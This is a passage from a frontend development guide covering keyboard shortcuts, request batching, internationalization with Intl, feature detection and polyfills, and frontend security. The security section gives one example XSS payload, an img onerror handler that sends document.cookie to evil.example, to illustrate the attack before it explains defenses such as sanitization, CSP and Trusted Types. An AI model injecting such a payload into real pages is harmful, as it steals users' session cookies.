    event.preventDefault();
    handler(event);
  });

  useEffect(() => {
    if (!enabled) return;
    const listener = (e: KeyboardEvent) => onKey(e);
    document.addEventListener('keydown', listener);
    return () => document.removeEventListener('keydown', listener);
  }, [enabled]);
}

declare function normalize(e: KeyboardEvent): string;
```

`useEffectEvent` (React 19.2+, see [06-react-guide.md §4.11](./06-react-guide.md#411-newest-additions-react-191-192-and-193)) is the right tool here: the listener is set up once, but always sees the latest `handler`. For an app with many shortcuts and scopes, a single provider holding the scope stack (like the vanilla manager) scales better than dozens of independent listeners.

### Pitfalls

- **Single-key shortcuts firing while typing.** The most common bug. Always check the event target.
- **Overriding browser and assistive technology shortcuts.** `Ctrl+T`, `Ctrl+W`, `Ctrl+L` belong to the browser; screen readers use many single keys in browse mode. WCAG 2.1.4 ("Character Key Shortcuts") requires that single-character shortcuts can be turned off, remapped, or only work when a component has focus.
- **Hard-coding `Ctrl`.** Mac users expect `Cmd`. Use a `mod` abstraction.
- **Layout assumptions.** `event.code === 'KeyZ'` is the `Y` key on a German keyboard. Use `event.key` for letters.
- **`Alt`/`Option` changes `event.key` on macOS** (`Option+K` produces `"˚"`). For Alt-based shortcuts, match on `event.code` instead.
- **Ignoring IME composition.** Users typing Chinese, Japanese or Korean press keys that produce intermediate characters; check `event.isComposing`.
- **Undiscoverable shortcuts.** If they're only in a blog post, nobody uses them. Show them in tooltips, menus, the palette and a `?` help dialog.

### When not to use it

- **As the only way to do something.** Every shortcut must have a visible, clickable (and focusable) alternative.
- **Single-key shortcuts in content-heavy or form-heavy apps** where users type a lot. Prefer modifier combinations.
- **Many shortcuts in a simple app.** Three well-chosen shortcuts (`/` search, `mod+k` palette, `?` help) beat thirty that nobody learns.

### Practice

1. Build the shortcut manager with scopes. Open a modal that pushes a scope and verify that page shortcuts don't fire while it's open, and that typing "j" in an input never triggers "next item".
2. Build a command palette with `mod+k`, filtering, keyboard navigation and a live region, reusing your capstone code.
3. Add a `?` help dialog generated from `shortcuts.list()`, showing platform-appropriate key names (`⌘` vs `Ctrl`).

Stuck? See the [hints and solutions for this topic](#s38-keyboard-shortcuts-and-command-palettes).

---

## 39. Request batching and API shape: REST vs GraphQL on the client

### The problem

A page shows 50 comments, each with an author avatar component. Each avatar fetches its user: **50 requests** for 50 users, many of them duplicates. Or a dashboard needs data from five endpoints, each depending on the last: five sequential round trips, each costing 100–300 ms on mobile. Or a list view fetches `/users/:id` returning 40 fields when it shows only a name.

These are **API-shape problems**: the way data is requested doesn't match the way the UI needs it. They show up as request waterfalls, "N+1 requests" and over-fetching, and they're often the biggest remaining performance problem after the obvious fixes.

### How it works

Three tools, from the client side outward:

1. **Request batching** (the DataLoader pattern): collect individual requests made during the same tick, then send **one** batched request (`GET /users?ids=1,2,3`) and hand each caller its own result. Combined with deduplication ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)), 50 avatar requests become one.
2. **Parallelizing and hoisting**: start independent requests at the same time (`Promise.all`), and fetch at the route level instead of deep in the tree, so child components don't wait for parents to render before starting their own requests (a "render waterfall").
3. **Changing the API's shape**: a backend-for-frontend (BFF) endpoint that returns exactly what a screen needs, or **GraphQL**, where the client describes the shape of the data it wants in one query.

**How batching works in time:** JavaScript runs the current task to completion, then runs all queued **microtasks** ([04-javascript-modern-syntax.md T1.20](./04-javascript-modern-syntax.md#t120-the-event-loop)). If every `load(id)` call pushes its ID into a queue and schedules a flush with `queueMicrotask`, all calls made during the same render or event handler are collected before the flush runs.

### Build it: a DataLoader-style batcher

```js
function createBatcher(batchFn, { maxBatchSize = 100 } = {}) {
  let queue = [];                       // [{ key, resolve, reject }]
  const cache = new Map();              // key → promise (dedupe within the page's lifetime)

  async function dispatch(batch) {
    try {
      const results = await batchFn(batch.map(item => item.key));   // one request for many keys
      batch.forEach((item, i) => {
        const value = results[i];
        if (value instanceof Error) item.reject(value);
        else item.resolve(value);
      });
    } catch (err) {
      batch.forEach(item => item.reject(err));   // the whole request failed: every key in it fails
    }
    // Failed promises STAY in the cache until clear(key): every caller of a key sees the same outcome,
    // and nothing re-requests a failing key in a loop. To retry, call clear(key) and load(key) again.
  }

  function flush() {
    const current = queue;
    queue = [];
    for (let i = 0; i < current.length; i += maxBatchSize) dispatch(current.slice(i, i + maxBatchSize));
  }

  return {
    load(key) {
      if (cache.has(key)) return cache.get(key);
      const promise = new Promise((resolve, reject) => {
        if (queue.length === 0) queueMicrotask(flush);   // first key this tick: schedule one flush
        queue.push({ key, resolve, reject });
      });
      cache.set(key, promise);
      return promise;
    },
    clear(key) { cache.delete(key); },   // after a mutation, or to retry a failed key
  };
}

// The batch function MUST return results in the same order as the keys, one per key.
const users = createBatcher(async (ids) => {
  const res = await fetch(`/api/users?ids=${ids.map(encodeURIComponent).join(',')}`);
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  const list = await res.json();                          // server may return them in any order
  const byId = new Map(list.map(u => [u.id, u]));
  return ids.map(id => byId.get(id) ?? new Error(`User ${id} not found`));
});

// 50 avatar components each call this during the same render → ONE request
const [a, b, c] = await Promise.all([users.load('u1'), users.load('u2'), users.load('u1')]);
```

The contract that makes it work: **results come back in key order, one per key**, with an `Error` for keys that failed individually, so one missing user doesn't fail the whole batch. This is the same contract as Facebook's `dataloader` package, originally built for GraphQL servers.

A variant batches **in time** rather than per tick: collect analytics events or log lines for a few seconds, then send them together with `sendBeacon` ([topic 31](#31-observability-error-tracking-rum-and-source-maps)). That's a debounce with `maxWait` ([topic 1](#1-debounce)) applied to network traffic.

### REST vs GraphQL from the client's point of view

| | REST (resource endpoints) | GraphQL (one endpoint, client-specified queries) |
|---|---|---|
| Fetching a screen's data | Often several requests, sometimes sequential | One query describing exactly the fields needed |
| Over-fetching | Common (fixed response shapes) | Rare (you ask for specific fields) |
| HTTP caching and CDNs | ✅ Natural: `GET` URLs cache well | ❌ Harder: usually `POST` to one URL; needs persisted queries for `GET` caching |
| Client cache | Simple keys (`['user', id]`) | Normalized caches (Apollo, urql, Relay) store entities by ID, so updating a user in one place updates every query that includes them |
| Errors | HTTP status codes | Usually `200 OK` with an `errors` array, possibly alongside partial data |
| Type safety | OpenAPI schemas and code generation | A typed schema is built in; code generation gives exact TypeScript types per query |
| Tooling cost | Low | Higher: schema, resolvers, query cost limits on the server, a client library |
| Good fit | Public APIs, simple CRUD, cache-heavy content | Many clients with different needs, deeply related data, fast-moving product UIs |

Neither is "better". Many teams use REST plus a **BFF** (an endpoint per screen, owned by the frontend team) to get GraphQL's "one request per screen" without its tooling cost. Whatever the API style, the client-side habits are the same: batch, deduplicate, cache, parallelize, and fetch as early as possible.

### Build it: removing a waterfall

```js
// ❌ Waterfall: three round trips in sequence, even though only the last two depend on the first
const user = await fetchJson(`/api/users/${id}`);
const orders = await fetchJson(`/api/orders?user=${user.id}`);
const recs = await fetchJson(`/api/recommendations?user=${user.id}`);

// ✅ The two dependent requests don't depend on EACH OTHER: run them in parallel
const user2 = await fetchJson(`/api/users/${id}`);
const [orders2, recs2] = await Promise.all([
  fetchJson(`/api/orders?user=${user2.id}`),
  fetchJson(`/api/recommendations?user=${user2.id}`),
]);

// ✅✅ If the IDs are already known (from the URL), start everything at once
const [user3, orders3, recs3] = await Promise.all([
  fetchJson(`/api/users/${id}`),
  fetchJson(`/api/orders?user=${id}`),
  fetchJson(`/api/recommendations?user=${id}`),
]);
```

Look for waterfalls in the DevTools **Network** panel's waterfall column: a staircase of requests that each start when the previous one ends.

### React version

The most common React waterfall is **fetch-on-render**: a parent fetches, renders a child after the data arrives, and the child then starts its own fetch. Fixes:
- **Fetch at the route level** with a router loader or a framework (React Router loaders, Next.js Server Components), so all of a page's requests start together, before any component renders.
- **Start requests early and read them later**: create the promises in a loader or an event handler and pass them down; components read them with `use()` inside `<Suspense>` ([06-react-guide.md §4.6](./06-react-guide.md#46-use)).
- **Use a batcher** inside data hooks so many small components can each ask for "their" entity:

```tsx
import { use } from 'react';

type User = { id: string; name: string; avatarUrl: string };
declare const users: { load(id: string): Promise<User> };   // the batcher above, typed

function Avatar({ userId }: { userId: string }) {
  const user = use(users.load(userId));   // cached promise: same id → same promise, no render loop
  return <img src={user.avatarUrl} alt={user.name} width={32} height={32} />;
}
```

This works with `use()` only because the batcher **caches the promise per key**: every render gets the same promise for the same ID. Creating a new promise during render would suspend forever.

That is also why the batcher keeps **failed** promises in its cache, which looks like it contradicts "don't cache errors" from [topic 5](#5-data-caching-deduplication-and-stale-while-revalidate). When a promise rejects, React renders the component again and expects `use()` to receive the *same* rejected promise, so it can pass the error to the nearest error boundary. If the batcher had forgotten the failed key, that re-render would create a fresh pending promise and a fresh request, and the component would sit on its Suspense fallback instead of ever showing an error (verified: with a "delete on failure" batcher, a failing endpoint leaves this component stuck on the fallback). The rule that reconciles both: **a failure stays cached until someone decides to retry.** The error boundary's Retry button calls `users.clear(userId)` and then resets the boundary. The real `dataloader` package makes a slightly different choice: it also caches a per-key `Error`, but forgets a batch that failed as a whole. That suits its home on the server, where each incoming request gets a fresh loader and nothing re-renders; behind `use()` in a browser, keep the failure until the user retries.

### Pitfalls

- **Wrong result order.** If the batch function returns results in server order instead of key order, users see each other's avatars. Always map results back by ID.
- **One failure failing the whole batch.** Return per-key errors where possible.
- **Unbounded batch sizes.** URLs have practical length limits; split large batches (`maxBatchSize`), or `POST` the IDs.
- **Caching forever.** A batcher's cache is per page or per request; clear it after mutations or on navigation, or it becomes a stale cache ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)). That includes failures: a key that failed keeps failing until you `clear()` it, so wire `clear` into your Retry button.
- **GraphQL queries that ask for everything.** It's possible to over-fetch with GraphQL too, and very deep queries can overload a server. Use fragments per component and rely on the server's query cost limits.
- **Treating GraphQL `200 OK` as success.** Check the `errors` array.

### When not to use it

- **When requests are already few.** Batching three requests adds complexity and delays the first response until the batch is ready.
- **When HTTP caching would do better.** Individually cacheable `GET /users/1` responses can be served from the browser cache or a CDN; one batched URL with a unique combination of IDs rarely is.
- **Adopting GraphQL to fix one slow page.** A single purpose-built endpoint is cheaper.

### Practice

1. Build `createBatcher`, then render 50 avatars from a fake API that logs each request. Prove that one request is made, and that duplicate IDs share one result.
2. Make the fake API return results in random order and with one missing ID. Check that every avatar still shows the right user and only the missing one shows an error.
3. Find a request waterfall in a real app's Network panel, draw its dependency graph, and rewrite the code to start every independent request at once.

Stuck? See the [hints and solutions for this topic](#s39-request-batching-and-api-shape-rest-vs-graphql-on-the-client).

---

## 40. Internationalization and localization

### The problem

Your app shows `1,234.5`, `12/03/2026` and "You have 1 messages". To a German user that number reads as one-point-two; to an American, the date is December 3rd while you meant March 12th; and the grammar is wrong in every language. Translate the UI to Arabic and the whole layout should mirror. Add 30 languages and your bundle carries every translation to every user.

**Internationalization (i18n)** is engineering the app so it *can* be adapted to any language and region. **Localization (l10n)** is the adaptation itself: translations, formats, imagery. Most of the hard bugs are i18n bugs, made by developers, long before a translator is involved.

### How it works

Five principles cover most of it:

1. **Never concatenate user-visible strings.** `"Hello " + name + ", you have " + n + " messages"` can't be translated: word order differs between languages. Use **message templates with placeholders**, translated as whole sentences.
2. **Let the platform format values.** The built-in `Intl` APIs know the rules for hundreds of locales: numbers, currencies, dates, relative times, lists, plurals, sorting, and word segmentation (see [04-javascript-modern-syntax.md T3.10](./04-javascript-modern-syntax.md#t310-intl-apis)).
3. **Plurals are not "1 vs many".** English has two plural forms; Arabic has six; Japanese has one. `Intl.PluralRules` tells you which form a number needs.
4. **Layout must not assume left-to-right or English text length.** German strings are often 30% longer; Arabic and Hebrew are right-to-left. Use CSS **logical properties** (`margin-inline-start` instead of `margin-left`) and `dir="rtl"`.
5. **Load only the current locale's messages.** Translations are code-split like routes ([topic 15](#15-lazy-loading-and-code-splitting)).

### Build it: formatting with `Intl`

```js
const locale = navigator.language;        // e.g. 'de-DE'; in a real app, from user settings or the URL

// Create formatters ONCE and reuse them: constructing Intl objects is relatively expensive
const fmt = {
  number: new Intl.NumberFormat(locale),
  price: new Intl.NumberFormat(locale, { style: 'currency', currency: 'EUR' }),
  date: new Intl.DateTimeFormat(locale, { dateStyle: 'medium' }),
  relative: new Intl.RelativeTimeFormat(locale, { numeric: 'auto' }),
  list: new Intl.ListFormat(locale, { type: 'conjunction' }),
  compact: new Intl.NumberFormat(locale, { notation: 'compact' }),
};

fmt.number.format(1234.5);                         // de-DE: "1.234,5"    en-US: "1,234.5"
fmt.price.format(19.99);                           // de-DE: "19,99 €"    en-US: "€19.99"
fmt.date.format(new Date(2026, 2, 12));            // de-DE: "12.03.2026" en-US: "Mar 12, 2026"
fmt.relative.format(-1, 'day');                    // de-DE: "gestern"    en-US: "yesterday"
fmt.list.format(['Anna', 'Ben', 'Chen']);          // de-DE: "Anna, Ben und Chen"
fmt.compact.format(1_250_000);                     // en-US: "1.3M"
```

Sorting and searching need locale rules too:

```js
const collator = new Intl.Collator('sv');          // Swedish sorts "ä" after "z"
['z', 'ä', 'a'].sort(collator.compare);            // → ['a', 'z', 'ä']

// Case- and accent-insensitive matching for search (the trie in topic 37 needs this too)
const loose = new Intl.Collator(undefined, { sensitivity: 'base' });
loose.compare('resume', 'Résumé') === 0;           // → true

// Counting "characters" the way users see them (emoji, combined accents)
const graphemes = [...new Intl.Segmenter(undefined, { granularity: 'grapheme' }).segment('👍🏽 ok')].length;  // → 4
```

`Intl.Segmenter` is Baseline since April 2024; it also splits words in languages without spaces (Japanese, Thai), which matters for search and text truncation.

### Build it: messages with plurals and lazy-loaded locales

```js
// locales/en.js
export default {
  inbox: { one: 'You have {count} message', other: 'You have {count} messages' },
  greeting: 'Hello, {name}!',
};
// locales/pl.js: Polish needs more plural forms
export default {
  inbox: {
    one: 'Masz {count} wiadomość',
    few: 'Masz {count} wiadomości',
    many: 'Masz {count} wiadomości',
    other: 'Masz {count} wiadomości',
  },
  greeting: 'Cześć, {name}!',
};
```

```js
let messages = {};
let pluralRules;
let currentLocale;

export async function setLocale(locale) {
  const base = locale.split('-')[0];
  const supported = ['en', 'pl', 'de', 'ar'];
  const chosen = supported.includes(base) ? base : 'en';             // fallback language
  messages = (await import(`./locales/${chosen}.js`)).default;      // one chunk per locale
  pluralRules = new Intl.PluralRules(locale);
  currentLocale = locale;
  document.documentElement.lang = locale;
  document.documentElement.dir = new Intl.Locale(locale).getTextInfo?.().direction ?? (chosen === 'ar' ? 'rtl' : 'ltr');
}

export function t(key, params = {}) {
  let template = messages[key] ?? key;                              // show the key if a translation is missing
  if (typeof template === 'object') {
    template = template[pluralRules.select(params.count ?? 0)] ?? template.other;
  }
  return template.replace(/\{(\w+)\}/g, (_, name) =>
    typeof params[name] === 'number' ? new Intl.NumberFormat(currentLocale).format(params[name]) : String(params[name] ?? ''));
}

await setLocale('pl-PL');
t('inbox', { count: 1 });   // "Masz 1 wiadomość"
t('inbox', { count: 3 });   // "Masz 3 wiadomości"  (the "few" form)
```

In production, use a library that implements the **ICU MessageFormat** standard (FormatJS/`react-intl`, i18next with ICU, or Lingui), which handles plurals, selects (gender), nested formats and extraction of strings for translators. `Intl.Locale.prototype.getTextInfo()` works in the current version of every major browser (Safari 17, Chrome 130 and, last, Firefox 153 in July 2026), but that is recent, and older Chrome and Safari versions exposed it as a `textInfo` property instead of a method. Hence the `?.` and the fallback above: a cheap way to stay correct on browsers a year or two old.

### Build it: right-to-left layouts with logical CSS

```css
/* ❌ Physical properties: wrong in RTL */
.card { margin-left: 16px; padding-right: 8px; text-align: left; border-left: 4px solid; }

/* ✅ Logical properties: flip automatically with dir="rtl" */
.card {
  margin-inline-start: 16px;
  padding-inline-end: 8px;
  text-align: start;
  border-inline-start: 4px solid;
}

/* Directional icons (arrows, "back" chevrons) must mirror; logos and clocks must not */
[dir="rtl"] .icon-chevron { transform: scaleX(-1); }
```

Flexbox and grid already follow the writing direction. Test RTL early: set `<html dir="rtl">` and look for anything that didn't flip.

### React version

```tsx
import { createContext, use, useMemo, type ReactNode } from 'react';

type Messages = Record<string, string | Partial<Record<Intl.LDMLPluralRule, string>>>;
type I18n = { locale: string; t: (key: string, params?: Record<string, string | number>) => string };

const I18nContext = createContext<I18n | null>(null);

export function I18nProvider({ locale, messages, children }: { locale: string; messages: Messages; children: ReactNode }) {
  const value = useMemo<I18n>(() => {
    const plurals = new Intl.PluralRules(locale);
    const numbers = new Intl.NumberFormat(locale);
    return {
      locale,
      t(key, params = {}) {
        const entry = messages[key];
        let template = typeof entry === 'object'
          ? entry[plurals.select(Number(params.count ?? 0))] ?? entry.other ?? key
          : entry ?? key;
        return template.replace(/\{(\w+)\}/g, (_, name: string) => {
          const v = params[name];
          return typeof v === 'number' ? numbers.format(v) : String(v ?? '');
        });
      },
    };
  }, [locale, messages]);
  return <I18nContext value={value}>{children}</I18nContext>;
}

export function useI18n(): I18n {
  const ctx = use(I18nContext);
  if (!ctx) throw new Error('useI18n must be used inside <I18nProvider>');
  return ctx;
}

function InboxBadge({ count }: { count: number }) {
  const { t } = useI18n();
  return <span>{t('inbox', { count })}</span>;
}
```

Load the messages for the active locale with `lazy`/`use()` or in a route loader, and put the locale in the URL (`/de/products`) so it's shareable and crawlable ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration)). Formatters are created in `useMemo`, once per locale, not on every render.

### Pitfalls

- **String concatenation and sentence fragments.** Translators need whole sentences with placeholders.
- **Formatting numbers and dates by hand** (`toFixed(2) + ' €'`, `d.getMonth() + 1 + '/' + d.getDate()`).
- **Time zones.** `new Date('2026-03-12')` is UTC midnight, which is March 11th in New York. Store instants in UTC, format in the user's time zone, and consider `Temporal` for date math ([04-javascript-modern-syntax.md T3.20](./04-javascript-modern-syntax.md#t320-temporal--new)).
- **Assuming text length.** Buttons that fit "Save" break with "Speichern". Let layouts grow; test with long pseudo-translations ("[Ŝåvé ţĥîš ðöçûméñţ !!!]").
- **Flags for languages.** A flag is a country, not a language (which flag is Spanish? English?). Use language names written in that language ("Deutsch", "Español").
- **Shipping every locale to every user.** Split locales into separate chunks, and remember date libraries' locale bundles too ([topic 23](#23-bundle-size-tree-shaking-and-performance-budgets)).
- **Hard-coded `lang`.** Set `<html lang>` to the current locale: screen readers use it to pick a pronunciation, and browsers use it for hyphenation and translation.
- **Creating `Intl` formatters inside loops or renders.** Reuse them.

### When not to use it

- **Full i18n machinery for an internal tool used in one language.** Still use `Intl` for numbers and dates (it's free), but skip message catalogs until there's a real second language.
- **Machine translation as the final step for important content** (legal text, medical or financial information). Use it to draft, then have humans review.
- **Auto-switching language from IP location.** Use the browser's language preferences and always let users choose.

### Practice

1. Replace every hand-formatted number, price and date in one of your projects with cached `Intl` formatters. Switch the locale to `de-DE`, `ja-JP` and `ar-EG` and look at the results.
2. Build the `t()` function with plurals and lazy-loaded locale files for English, Polish and Arabic. Verify the Polish "few" form and that only the active locale's chunk is downloaded.
3. Convert a layout to CSS logical properties, switch to `dir="rtl"`, and fix everything that doesn't mirror correctly.

Stuck? See the [hints and solutions for this topic](#s40-internationalization-and-localization).

---

## 41. Feature detection, polyfills and progressive enhancement

### The problem

The web runs on browsers you don't control: a three-year-old iPhone that can't update, a corporate Windows machine with a locked-down browser, a smart TV, a feature still behind a flag in one engine. Your app uses `scheduler.yield()`, View Transitions, `popover` and container queries. What happens for users whose browser lacks one of them?

There are three bad answers: break the page, block the browser with "please upgrade", or never use anything new. The good answer is a strategy: **detect features, provide fallbacks for what's essential, and layer enhancements on top of a baseline that works everywhere you care about.**

### How it works

Four ideas, from most to least important:

1. **Progressive enhancement**: start with something that works with the least capable technology (often HTML forms and links that work before JavaScript loads), then enhance it with CSS and JavaScript where supported. If the enhancement fails, the baseline still works.
2. **Feature detection, not browser detection**: check whether the *feature* exists (`'IntersectionObserver' in window`, `CSS.supports('container-type: inline-size')`), never parse the user agent string to guess. User agent strings lie, change and freeze; features are what you actually depend on.
3. **Polyfills and transpilation**: a **polyfill** adds a missing API in JavaScript (for example `structuredClone` in an older browser); **transpilation** rewrites new *syntax* into old syntax at build time (Babel, esbuild, SWC). Syntax can't be polyfilled; APIs can.
4. **A support policy**: decide which browsers you support (a `browserslist` query, or "Baseline Widely available"), and let tools derive transpilation and polyfills from that one decision. See [04-javascript-modern-syntax.md §1.4](./04-javascript-modern-syntax.md#14-checking-support-transpiling-polyfills) for how ECMAScript support and transpiling work.

**Baseline** is the shared vocabulary for support: a feature is "Newly available" once it works in the latest Chrome, Edge, Firefox and Safari, and "Widely available" 30 months later. MDN, caniuse and web.dev show Baseline badges, and tools can target them.

### Build it: feature detection patterns

```js
// JavaScript APIs: check existence
const supports = {
  intersectionObserver: 'IntersectionObserver' in window,
  viewTransitions: typeof document.startViewTransition === 'function',
  schedulerYield: typeof globalThis.scheduler?.yield === 'function',
  popover: HTMLElement.prototype.hasOwnProperty('popover'),
  share: typeof navigator.share === 'function',
};

// CSS features: CSS.supports() in JS, or @supports in CSS
const containerQueries = CSS.supports('container-type', 'inline-size');

// Event support: check the handler property
const scrollEnd = 'onscrollend' in window;

// Entry types for performance observers
const loaf = PerformanceObserver.supportedEntryTypes?.includes('long-animation-frame');
```

```css
/* Baseline layout for everyone */
.cards { display: flex; flex-wrap: wrap; gap: 16px; }

/* Enhancement where supported */
@supports (container-type: inline-size) {
  .card-wrapper { container-type: inline-size; }
  @container (width > 500px) { .card { display: grid; grid-template-columns: 160px 1fr; } }
}
```

Then **branch on capability**, always with a working fallback:

```js
function onScrollEnd(el, handler) {
  if ('onscrollend' in window) {
    el.addEventListener('scrollend', handler);
    return () => el.removeEventListener('scrollend', handler);
  }
  const debounced = debounce(handler, 150);                // debounce from topic 1 as the fallback
  el.addEventListener('scroll', debounced, { passive: true });
  return () => { el.removeEventListener('scroll', debounced); debounced.cancel(); };
}
```

### Build it: loading polyfills only when needed

Shipping polyfills to every user penalizes the majority with modern browsers. Load them conditionally, before the app starts:

```js
// polyfills.js: runs first, loads only what this browser is missing
const needed = [];
if (!('structuredClone' in globalThis)) needed.push(import('core-js/actual/structured-clone'));
if (!('IntersectionObserver' in window)) needed.push(import('intersection-observer'));
await Promise.all(needed);

await import('./app.js');   // start the app once the environment is ready
```

For your bundle as a whole, configure the target once: `build.target` in Vite (which defaults to a Baseline-Widely-available set of browsers in recent versions), or a `browserslist` entry that Babel, Autoprefixer and other tools read. Transpiling to very old targets makes code bigger and slower for everyone ([topic 23](#23-bundle-size-tree-shaking-and-performance-budgets)).

### Build it: a form that works before JavaScript

The classic progressive enhancement example. The HTML works on its own; JavaScript makes it nicer:

```html
<form action="/search" method="get" id="search-form">
  <label for="q">Search</label>
  <input id="q" name="q" type="search">
  <button type="submit">Search</button>
</form>
<div id="results"></div>
```

```js
const form = document.getElementById('search-form');
form.addEventListener('submit', async (event) => {
  event.preventDefault();                       // JS available: enhance
  const q = new FormData(form).get('q');
  history.pushState(null, '', `?q=${encodeURIComponent(q)}`);   // topic 14: the URL stays the source of truth
  renderResults(await fetchJson(`/api/search?q=${encodeURIComponent(q)}`));
});
// Without JavaScript (or before it loads, or if it crashes), the form still submits to /search.
```

React 19 form Actions and server-rendered frameworks build on the same idea: a `<form action={serverFunction}>` can submit before hydration ([topic 10](#10-forms-at-scale-validation-and-async-checks)).

### React version

- Feature detection runs in the browser, so in server-rendered apps do it **after mount** (in an effect or `useSyncExternalStore` with a server snapshot), or the server and client render differently (a hydration mismatch).
- Render the baseline on the server and enhance on the client: for example, render a plain `<select>` server-side and swap in a custom combobox after hydration only if needed.
- Prefer **CSS** detection (`@supports`) for visual enhancements; it needs no JavaScript and can't cause hydration mismatches.

```tsx
import { useSyncExternalStore } from 'react';

const noop = () => () => {};
export function useSupports(check: () => boolean): boolean {
  // Client snapshot runs the check; server snapshot assumes "not supported", so the baseline renders first
  return useSyncExternalStore(noop, check, () => false);
}

function ShareButton({ url }: { url: string }) {
  const canShare = useSupports(() => typeof navigator.share === 'function');
  return canShare
    ? <button type="button" onClick={() => navigator.share({ url })}>Share</button>
    : <button type="button" onClick={() => navigator.clipboard.writeText(url)}>Copy link</button>;
}
```

### Pitfalls

- **User-agent sniffing.** It breaks when browsers update, misidentifies browsers, and blocks capable ones. Detect features.
- **Detection that passes but behaves differently.** An API can exist but be partially implemented. Detect the specific option you need when possible (`CSS.supports('selector(:has(a))')`).
- **Polyfilling everything for everyone.** Big bundles for users who don't need them. Load conditionally.
- **"Works in my browser" testing.** Test in at least one browser from each engine (Chromium, Gecko/Firefox, WebKit/Safari), including Safari on iOS, where every browser uses WebKit. Playwright runs all three engines.
- **Enhancements that hide content until JavaScript loads.** If the baseline markup is hidden with CSS and shown by JS, a script error means a blank page.
- **Forgetting the "loading" period.** Even modern browsers spend seconds without your JavaScript on slow connections. Progressive enhancement makes that period useful.

### When not to use it

- **Pure apps that can't work without JavaScript** (a photo editor, a game). A no-JS fallback is pointless; a clear message and good error handling are enough.
- **Polyfills for features that are cosmetic.** If View Transitions aren't supported, just skip the animation; don't polyfill motion.
- **Supporting browsers nobody uses.** Let analytics and your support policy decide. Every supported browser has a cost in testing and bundle size.

### Practice

1. Write a `supports` module for the features your project uses and branch on it, with fallbacks for each. Test the fallbacks by temporarily deleting the API (`delete window.IntersectionObserver`) in DevTools before your code runs.
2. Build the search form so it works with JavaScript disabled (DevTools → Settings → Debugger → Disable JavaScript), then enhance it.
3. Set up conditional polyfill loading and compare the bundle sizes a modern and an old browser download.

Stuck? See the [hints and solutions for this topic](#s41-feature-detection-polyfills-and-progressive-enhancement).

---

## 42. Frontend security essentials

### The problem

The browser runs code from many sources, on behalf of users who are logged in to many sites. Frontend developers are the first line of defense against several common attack types.

### How it works: the browser's trust model

The browser's core rule is the **same-origin policy**: code from one origin (scheme + host + port) can't read data from another. Almost every frontend attack is a way around it: get your code to run *inside* the trusted origin (XSS), make the user's browser send a request *with* their credentials (CSRF), or trick them into clicking something on your page from another one (clickjacking). Each defense below closes one of those doors, and they work in layers: if one fails, the next should still hold.

### Build it: preventing XSS (cross-site scripting), the big one

**What it is:** an attacker gets *their* JavaScript to run on *your* page, in your users' browsers. That script can read the page, act as the user, and steal data.

```js
// VULNERABLE: user-controlled text inserted as HTML
comment.innerHTML = userComment;
// userComment = '<img src=x onerror="fetch(`https://evil.example/?c=${document.cookie}`)">'
```

**Defenses:**
- Insert text as **text**: `textContent`, or `{value}` in React/Vue/Angular templates, which escape automatically.
- If you truly must render user HTML (rich text, Markdown output), **sanitize** it with a library like **DOMPurify** first.
- Treat `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, React's `dangerouslySetInnerHTML` and Vue's `v-html` as **red flags** in code review.
- Validate URLs before using them in `href`: `javascript:alert(1)` is a valid URL that runs code when clicked. Allow only `http:` and `https:`.

```js
function safeHref(url) {
  try {
    const { protocol } = new URL(url, location.origin);
    return protocol === 'https:' || protocol === 'http:' ? url : '#';
  } catch {
    return '#';
  }
}
```

### Build it: CSP (Content Security Policy) as a safety net

A response header telling the browser which sources of scripts, styles and images are allowed. Even if an attacker injects a `<script>`, CSP can stop it from running:

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; img-src 'self' https://images.example-cdn.com; object-src 'none'; frame-ancestors 'none'
```

Avoid `'unsafe-inline'` and `'unsafe-eval'` in `script-src`; they disable most of CSP's protection. Nonces or hashes allow specific inline scripts safely.

### Build it: Trusted Types, enforcing "no raw HTML" in code

CSP can also lock down the **DOM sinks** that cause XSS. With Trusted Types enforced, assigning a plain string to `innerHTML` (and similar sinks) throws; only values created by a policy you define are accepted. Trusted Types are Baseline since February 2026.

```text
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types app-html
```

```js
// One reviewed place where HTML is allowed to become markup
const appHtml = trustedTypes.createPolicy('app-html', {
  createHTML: (input) => DOMPurify.sanitize(input),
});

element.innerHTML = appHtml.createHTML(userMarkdownAsHtml);   // ✅ allowed
element.innerHTML = userComment;                              // ❌ throws a TypeError under enforcement
```

Start with `Content-Security-Policy-Report-Only` to collect violations without breaking anything, then enforce.

### CSRF (cross-site request forgery)

**What it is:** a malicious site makes the user's browser send a request to *your* site. The browser attaches the user's cookies automatically, so the request looks legitimate, for example a hidden form that submits "transfer money".

**Defenses:**
- `SameSite=Lax` or `SameSite=Strict` cookies, which aren't sent on most cross-site requests. **Set the attribute explicitly.** Only Chromium browsers treat a cookie without `SameSite` as `Lax`; Firefox and Safari don't apply that default, so a cookie that leaves it out is still sent on cross-site `POST`s there.
- CSRF tokens for state-changing requests.
- Never change state with `GET` requests.

### CORS: often misunderstood

**CORS doesn't protect your server.** It's the browser **relaxing** the same-origin policy, which by default stops JavaScript on `site-a.com` from reading responses from `api.site-b.com`. The *server* opts in with headers like `Access-Control-Allow-Origin: https://site-a.com`.

- A CORS error means the **server** needs to send the right headers. You can't fix it from frontend code.
- `Access-Control-Allow-Origin: *` together with credentials isn't allowed, for good reason.
- CORS doesn't stop tools like `curl`. Your API still needs real authentication.

### Build it: containing third-party scripts

Analytics, chat widgets, A/B testing tools, ad tags and tag managers run **with the same power as your own code**: they can read the page, the cookies JavaScript can access, and keystrokes in forms. A compromised vendor means a compromised site. Defenses, from strongest to weakest:

- **Don't load it.** Every third-party script needs an owner and a reason. Remove the ones nobody can justify.
- **Isolate it in a sandboxed iframe** on a different origin when it doesn't need your page (embeds, widgets): `<iframe sandbox="allow-scripts" src="https://widget.example">` gives it its own origin with no access to your DOM or cookies.
- **Pin the exact file with Subresource Integrity (SRI)** when loading a fixed version from a CDN. The browser refuses the file if a single byte changes:

```html
<script src="https://cdn.example.com/lib@4.2.1/lib.min.js"
        integrity="sha384-…base64 hash of the exact file…"
        crossorigin="anonymous"></script>
```

- **Allow-list it in CSP** (`script-src 'self' https://cdn.example.com`) so injected scripts from other origins can't run, and use `connect-src` to limit where data can be sent.
